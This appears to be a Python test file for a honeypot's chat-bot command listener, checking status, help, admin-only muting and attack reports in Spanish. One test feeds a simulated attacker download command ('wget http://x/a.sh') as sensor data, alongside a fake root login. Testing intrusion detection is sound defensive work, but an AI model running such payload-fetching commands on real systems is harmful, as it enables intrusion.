import asyncio
import json

import httpx

from app.alerts.commands import CommandListener
from app.alerts.handlers import build_commands
from app.attacks.repository import SqliteRepository
from app.attacks.service import AttackService
from app.events.service import IngestService
from app.reports.service import ReportService
from app.sensors.service import SensorService
from tests.helpers import Clock, FakeNotifier, ev

CHAT = "-1001"


def build():
    sent: list[dict] = []

    def handler(request: httpx.Request) -> httpx.Response:
        sent.append(json.loads(request.content))
        return httpx.Response(200, json={"ok": True, "result": {"message_id": 1}})

    repo, fake, clock = SqliteRepository(":memory:"), FakeNotifier(), Clock()
    ingest = IngestService(repo, fake, idle_seconds=1800, clock=clock)
    attacks = AttackService(repo, clock)
    reports = ReportService(repo, attacks, clock)
    sensors = SensorService(repo, fake, clock=clock)
    listener = CommandListener(
        "TOKEN", CHAT, build_commands(attacks, reports, sensors, fake),
        allowed_user_ids=frozenset({"42"}),
        client=httpx.AsyncClient(transport=httpx.MockTransport(handler)))
    return listener, ingest, fake, clock, sent


def update(text, chat=CHAT, user="7", uid=1):
    return {"update_id": uid, "message": {"chat": {"id": int(chat)}, "from": {"id": int(user)},
                                          "text": text}}


def test_messages_from_other_chats_are_ignored():
    async def run():
        listener, _, _, _, sent = build()
        await listener.handle_update(update("/estado", chat="-999"))
        return sent

    assert asyncio.run(run()) == []


def test_status_and_help():
    async def run():
        listener, ingest, _, _, sent = build()
        await ingest.ingest("nivel1-abierto", ev("connection", dst_port=22))
        await ingest.drain()
        await listener.handle_update(update("/estado"))
        await listener.handle_update(update("/ayuda"))
        return sent

    status, help_msg = asyncio.run(run())
    assert "nivel1-abierto" in status["text"] and "Ataques activos: <b>1</b>" in status["text"]
    assert "/reporte" in help_msg["text"] and "/silenciar" in help_msg["text"]


def test_admin_commands_need_an_allowed_user():
    async def run():
        listener, _, fake, _, sent = build()
        await listener.handle_update(update("/silenciar 30", user="7"))
        denied = fake.muted
        await listener.handle_update(update("/silenciar 30", user="42"))
        return sent, denied, fake.muted

    sent, denied, muted = asyncio.run(run())
    assert denied == 0 and "administradores" in sent[0]["text"]
    assert muted == 30 and "30 min" in sent[1]["text"]


def test_report_of_open_attack_is_refused_then_available_when_closed():
    async def run():
        listener, ingest, _, clock, sent = build()
        res = await ingest.ingest("nivel1-abierto", ev("command", command="wget http://x/a.sh"))
        await ingest.drain()
        await listener.handle_update(update(f"/reporte {res['attack_id']}"))
        clock.advance(1900)
        await ingest.sweep()
        await listener.handle_update(update(f"/reporte {res['attack_id']}"))
        return sent

    refused, report = asyncio.run(run())
    assert "sigue activo" in refused["text"]
    assert "Reporte del ataque" in report["text"] and "T1105" in report["text"]


def test_general_report_ip_top_and_errors():
    async def run():
        listener, ingest, _, clock, sent = build()
        await ingest.ingest("nivel1-abierto", ev("login_failed", username="root", password="123"))
        await ingest.ingest("nivel1-abierto", ev("command", command="id"))
        await ingest.drain()
        clock.advance(1900)
        await ingest.sweep()
        for text in ("/reporte 24h", "/top", "/ip 203.0.113.5", "/ip nada", "/reporte 5x",
                     "/ataque 999", "/comparar", "/ultimos 3", "/abiertos"):
            await listener.handle_update(update(text))
        return [m["text"] for m in sent]

    general, top, ip, bad_ip, bad_period, missing, compare, last, open_now = asyncio.run(run())
    assert "Ataques finalizados: <b>2</b>" in general and "Intrusión" in general
    assert "root" in top
    assert "203.0.113.5" in ip
    assert "IP válida" in bad_ip and "Periodo invalido" in bad_period
    assert "no encontrado" in missing
    assert "nivel1-abierto" in compare and "#" in last and "No hay ataques" in open_now


def test_unknown_commands_are_silent():
    async def run():
        listener, _, _, _, sent = build()
        await listener.handle_update(update("/loquesea"))
        await listener.handle_update(update("hola"))
        return sent

    assert asyncio.run(run()) == []
